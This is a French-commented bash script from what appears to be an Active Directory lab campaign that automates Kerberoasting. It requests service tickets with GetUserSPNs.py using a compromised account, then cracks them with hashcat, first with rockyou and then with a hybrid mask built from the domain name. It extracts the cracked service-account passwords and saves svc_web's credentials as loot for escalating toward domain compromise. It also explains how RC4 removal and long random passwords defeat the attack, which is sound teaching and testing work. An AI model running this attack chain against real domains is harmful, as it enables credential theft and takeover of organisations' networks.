#!/usr/bin/env bash
#
# Phase 3.3 - Kerberoasting.
#
# Tout utilisateur authentifie peut demander un ticket de service pour
# n'importe quel servicePrincipalName. Ce n'est pas un defaut : c'est le
# fondement de Kerberos. Le ticket rendu est chiffre avec la cle du compte
# qui porte le SPN -- et quand ce compte est un compte UTILISATEUR dont le
# mot de passe a ete choisi par un humain, ce chiffrement devient une offre
# de cassage hors ligne.
#
# Le point d'analyse central de la campagne est ici : deux comptes resistent
# au dictionnaire generique POUR DES RAISONS OPPOSEES, et les confondre
# serait une faute. L'attaque hybride du paragraphe 3 fait la difference.
#
# Usage :
#   ./03-kerberoasting.sh
#   ETAT_LAB=30-corrige ./03-kerberoasting.sh
#
cd "$(dirname "$0")" || exit 1
source ./00-commun.sh

banniere "Phase 3.3 : Kerberoasting (etat $ETAT_LAB)"

preuves_init '04-kerberoasting' || exit 1
verifier_horloge || exit 1
verifier_outils GetUserSPNs.py hashcat || {
    log 'Outils indispensables absents, abandon.' ERR
    exit 1
}

# Le compte obtenu en AS-REP. A defaut, le compte standard du laboratoire :
# l'attaque ne demande qu'un identifiant valide, quel qu'il soit.
butin_charger
UTILISATEUR="$(butin_lire 'PIVOT_USER')"
MOTDEPASSE="$(butin_lire 'PIVOT_PASS')"

if [ -z "$UTILISATEUR" ]; then
    log 'Aucun compte dans le butin, repli sur le compte standard.' WARN
    log 'Hypothese : un compte utilisateur a ete compromis par hameconnage.' WARN
    UTILISATEUR="$USER_BAS"
    MOTDEPASSE="$PASS_BAS"
fi
log "Compte utilise : $UTILISATEUR"

# --------------------------------------------------------------------------
# 1. Enumeration et demande des tickets
# --------------------------------------------------------------------------
log ''
log "--- 1. Comptes porteurs d'un SPN ---"

trace '01-getuserspns-liste' \
    GetUserSPNs.py "$DOMAINE_FQDN/$UTILISATEUR:$MOTDEPASSE" -dc-ip "$DC_IP"

pause_demo

log ''
log '--- 2. Demande des tickets de service ---'

HASHES="$DOSSIER_PREUVES/tgs.hash"

# -request : demande effectivement un ticket pour chaque SPN trouve.
# Cote controleur, cela ne produit qu'un 4769 par ticket, indiscernable
# d'une utilisation normale sans supervision dediee.
ECRAN_LIGNES=6
ECRAN_CLE=1   # etape cle de la video : les tickets de service
trace '02-getuserspns-tickets' \
    GetUserSPNs.py "$DOMAINE_FQDN/$UTILISATEUR:$MOTDEPASSE" \
        -dc-ip "$DC_IP" \
        -request \
        -outputfile "$HASHES"

NB_HASH=0
[ -s "$HASHES" ] && NB_HASH=$(grep -c '^\$krb5tgs\$' "$HASHES" 2>/dev/null || echo 0)
log ''
log "Tickets obtenus : $NB_HASH" VULN

if [ "$NB_HASH" -eq 0 ]; then
    # On DIAGNOSTIQUE, on n'affirme pas. Zero ticket a trois causes qui n'ont
    # pas du tout le meme sens, et l'ancien message -- « verifie que
    # l'utilisateur s'authentifie et que des SPN existent » -- etait FAUX sur
    # les deux points dans le cas le plus frequent apres durcissement : le
    # compte s'authentifie tres bien et les SPN sont tous listes.
    SORTIE_TGS="$DOSSIER_PREUVES/02-getuserspns-tickets.txt"
    LISTE_SPN="$DOSSIER_PREUVES/01-getuserspns-liste.txt"

    # grep -c ecrit toujours un nombre ; il rend 1 quand il ne trouve rien,
    # donc un « || echo 0 » ajouterait un SECOND zero et la comparaison
    # arithmetique echouerait sur « 0\n0 ». On neutralise par defaut de
    # variable, pas par alternative de commande.
    NB_REFUS=$(grep -c 'KDC_ERR_ETYPE_NOSUPP' "$SORTIE_TGS" 2>/dev/null)
    NB_REFUS=${NB_REFUS:-0}
    NB_SPN=$(grep -cE '^[A-Za-z][A-Za-z0-9]*/' "$LISTE_SPN" 2>/dev/null)
    NB_SPN=${NB_SPN:-0}

    log ''

    # Cas 1 : le KDC refuse d'emettre faute du type de chiffrement demande.
    if [ "$NB_REFUS" -gt 0 ]; then
        log "AUCUN ticket : le KDC refuse d'emettre pour $NB_REFUS compte(s)," OK
        log 'avec KDC_ERR_ETYPE_NOSUPP.' OK
        log ''
        log "L'enumeration a pourtant reussi : $NB_SPN SPN listes et le compte" OK
        log "$UTILISATEUR authentifie. Ce qui manque est le CHIFFREMENT." OK
        log 'GetUserSPNs demande un ticket RC4 ; les comptes de service ne' OK
        log 'supportent plus que AES, et le controleur refuse donc d emettre.' OK
        if [ "$ETAT_LAB" = '20-vulnerable' ]; then
            log "Sur 20-vulnerable c'est anormal : verifie que le scenario 2.1" WARN
            log 'a bien ete applique sur DC01.' WARN
            exit 1
        fi
        log ''
        log "Sur $ETAT_LAB, C'EST LE RESULTAT ATTENDU." OK
        log "L'attaque ne devient pas plus difficile : elle n'obtient plus la" OK
        log 'matiere a casser. Le correctif a retire le chiffrement dont elle' OK
        log 'depend -- ni le compte, ni le SPN, qui restent visibles.' OK
        ce_que_ca_prouve 'RC4 retire : le KDC refuse le ticket, il n y a rien a casser.'
        exit 2
    fi

    # Cas 2 : plus aucun SPN porte par un compte utilisateur.
    if [ "$NB_SPN" -eq 0 ]; then
        log 'AUCUN compte utilisateur ne porte de SPN dans le domaine.' OK
        log "Sans SPN, il n'y a pas de ticket de service a demander." OK
        if [ "$ETAT_LAB" = '20-vulnerable' ]; then
            log "Sur 20-vulnerable c'est anormal : le scenario 2.1 cree cinq" WARN
            log 'comptes de service porteurs de SPN.' WARN
            exit 1
        fi
        ce_que_ca_prouve 'Plus aucun SPN sur un compte utilisateur : plus de surface.'
        exit 2
    fi

    # Cas 3 : cause non identifiee. On ne la devine pas, on renvoie a la
    # sortie brute, qui est conservee entiere.
    log 'Aucun ticket obtenu, et la cause n est PAS identifiee.' WARN
    log "$NB_SPN SPN listes, aucun refus de chiffrement dans la sortie." WARN
    log "Lis la sortie brute : $(basename "$SORTIE_TGS")" WARN
    exit 1
fi

# Le type de chiffrement se lit dans le marqueur du condensat et determine a
# lui seul la rentabilite du cassage.
NB_RC4=$(grep -c '^\$krb5tgs\$23\$' "$HASHES" 2>/dev/null || echo 0)
NB_AES=$(grep -c '^\$krb5tgs\$18\$' "$HASHES" 2>/dev/null || echo 0)
log "  dont RC4  (\$krb5tgs\$23\$) : $NB_RC4"
log "  dont AES256 (\$krb5tgs\$18\$) : $NB_AES"

if [ "$NB_RC4" -eq 0 ] && [ "$NB_AES" -gt 0 ]; then
    log ''
    log 'Tous les tickets sont en AES256.' OK
    log "L'attaque reste POSSIBLE -- elle l'est toujours, c'est inevitable --" OK
    log "mais la cle n'est plus le condensat NT : AES256 impose 4096" OK
    log "iterations de derivation, et le debit de cassage s'effondre de" OK
    log 'plusieurs ordres de grandeur a mot de passe egal.' OK
    ce_que_ca_prouve "RC4 elimine : le cassage passe de quelques secondes a hors de portee."
fi

pause_demo

# --------------------------------------------------------------------------
# 3. Cassage : dictionnaire generique puis attaque ciblee
# --------------------------------------------------------------------------
DICO=''
for candidat in \
    "${DICO_ROCKYOU:-}" \
    "$HOME/rockyou.txt" \
    /usr/share/wordlists/rockyou.txt \
    /opt/wordlists/rockyou.txt
do
    [ -n "$candidat" ] && [ -s "$candidat" ] && { DICO="$candidat"; break; }
done

if [ -z "$DICO" ]; then
    log 'rockyou.txt introuvable. DICO_ROCKYOU=/chemin/rockyou.txt' ERR
    exit 1
fi

MODE=13100
[ "$NB_RC4" -eq 0 ] && [ "$NB_AES" -gt 0 ] && MODE=19700   # TGS-REP AES256
POTFILE="$DOSSIER_PREUVES/hashcat.potfile"

log ''
log "--- 3. Dictionnaire generique (mode $MODE) ---"

ECRAN_FILTRE=filtre_hashcat
trace '03-hashcat-dictionnaire' \
    hashcat -m "$MODE" -a 0 "$HASHES" "$DICO" \
        --force --potfile-path "$POTFILE"

ECRAN_FILTRE=filtre_motdepasse
trace '04-hashcat-resultats-dictionnaire' \
    hashcat -m "$MODE" "$HASHES" --show --potfile-path "$POTFILE"

# grep -c ':' comptait AUSSI les six lignes d'en-tete de tracabilite que
# trace ecrit en tete de chaque preuve (« # Preuve : », « # Date (UTC) : »...),
# qui contiennent toutes un deux-points. Deux comptes casses etaient donc
# annonces comme huit, et le bilan affichait une regression la ou l'attaque
# ciblee avait progresse. On ne compte que les lignes de resultat.
NB_APRES_DICO=$(grep -c '^\$krb5tgs\$' "$DOSSIER_PREUVES/04-hashcat-resultats-dictionnaire.txt" 2>/dev/null || echo 0)
pause_demo

# --------------------------------------------------------------------------
# 4. Attaque hybride ciblee
#
# C'est la demonstration la plus importante du chapitre. Le vocabulaire est
# construit a partir du SEUL nom de domaine, lisible anonymement dans le
# rootDSE. Cinq variantes suffixees par quatre chiffres et un caractere
# special produisent 1 650 000 candidats -- neuf fois moins que rockyou --
# et atteignent un mot de passe que rockyou n'avait pas.
#
# Un dictionnaire generique mesure la POPULARITE d'un mot de passe, pas son
# entropie. Contre une cible nommee, l'attaquant construit son vocabulaire.
# --------------------------------------------------------------------------
log ''
log '--- 4. Attaque hybride ciblee sur le nom du domaine ---'

NOM_COURT="${DOMAINE_FQDN%%.*}"          # pfa
MOTS="$DOSSIER_PREUVES/mots-cibles.txt"
{
    printf '%s\n' "$NOM_COURT"
    printf '%s\n' "${NOM_COURT^}"        # Pfa
    printf '%s\n' "${NOM_COURT^^}"       # PFA
    printf '%s\n' "$DOMAINE_NB"
    printf '%s\n' "${DOMAINE_NB,,}"
} | sort -u > "$MOTS"

log "Vocabulaire : $(wc -l < "$MOTS") mots, construits sur le nom du domaine"
log 'Ce nom a ete obtenu ANONYMEMENT, dans le rootDSE, en phase 3.1.'

# -a 6 : hybride, mot du dictionnaire suivi d'un masque.
# ?d?d?d?d?s : quatre chiffres puis un caractere special -- soit le motif
# "organisation + annee + ponctuation", le plus repandu en entreprise.
ECRAN_FILTRE=filtre_hashcat
trace '05-hashcat-hybride' \
    hashcat -m "$MODE" -a 6 "$HASHES" "$MOTS" '?d?d?d?d?s' \
        --force --potfile-path "$POTFILE"

ECRAN_FILTRE=filtre_motdepasse
ECRAN_LIGNES=6
ECRAN_CLE=1   # etape cle de la video : les mots de passe de service casses
trace '06-hashcat-resultats-final' \
    hashcat -m "$MODE" "$HASHES" --show --potfile-path "$POTFILE"

# --------------------------------------------------------------------------
# 5. Butin
# --------------------------------------------------------------------------
log ''
log '--- 5. Comptes de service compromis ---'

RESULTATS="$DOSSIER_PREUVES/06-hashcat-resultats-final.txt"
CASSES="$DOSSIER_PREUVES/comptes-service-casses.txt"
: > "$CASSES"

if [ -s "$RESULTATS" ]; then
    grep '^\$krb5tgs\$' "$RESULTATS" 2>/dev/null | while IFS= read -r ligne; do
        # Forme : $krb5tgs$23$*compte$REALM$spn*$...:motdepasse
        compte=$(printf '%s' "$ligne" | sed -n 's/^\$krb5tgs\$[0-9]*\$\*\([^$]*\)\$.*/\1/p')
        motdepasse="${ligne##*:}"
        [ -n "$compte" ] && [ -n "$motdepasse" ] && \
            printf '%s:%s\n' "$compte" "$motdepasse" >> "$CASSES"
    done
fi

NB_CASSES=0
[ -s "$CASSES" ] && NB_CASSES=$(wc -l < "$CASSES")

log "Comptes de service casses : $NB_CASSES sur $NB_HASH"
while IFS=: read -r compte motdepasse; do
    log "  $compte : $motdepasse" VULN
    # svc_web porte la delegation contrainte : c'est lui qui ouvre la
    # premiere voie vers la compromission du domaine.
    if [ "$compte" = 'svc_web' ]; then
        butin_ecrire 'SVC_WEB_USER' "$compte"
        butin_ecrire 'SVC_WEB_PASS' "$motdepasse"
    fi
done < "$CASSES"

if [ "$NB_CASSES" -eq 0 ]; then
    log ''
    log 'Aucun mot de passe retrouve, ni au dictionnaire ni en hybride.' OK
    if [ "$ETAT_LAB" != '20-vulnerable' ]; then
        log "Sur $ETAT_LAB, C'EST LE RESULTAT ATTENDU." OK
        log "Les tickets sont toujours delivres -- impossible de l'empecher --" OK
        log 'mais 32 caracteres aleatoires ne tombent sous aucune attaque.' OK
        ce_que_ca_prouve "Le ticket est obtenu, le secret reste hors de portee."
    fi
    exit 2
fi

# --------------------------------------------------------------------------
log ''
log '--- Bilan ---'
log "$NB_CASSES comptes de service compromis dont le mot de passe etait faible."
log ''
log 'Lire la difference entre les deux cassages :'
log "  dictionnaire generique : $NB_APRES_DICO compte(s)"
log "  apres l'attaque ciblee : $NB_CASSES compte(s)"
log ''
log '« A resiste » ne veut pas dire « est robuste ». Le compte tombe en' VULN
log "hybride etait faible, simplement absent d'un dictionnaire de 2009 qui" VULN
log 'ne peut contenir aucune annee future.' VULN
ce_que_ca_prouve "Un espace de recherche 9 fois plus petit reussit la ou le gros echoue."
log ''
log "Preuves : $DOSSIER_PREUVES"
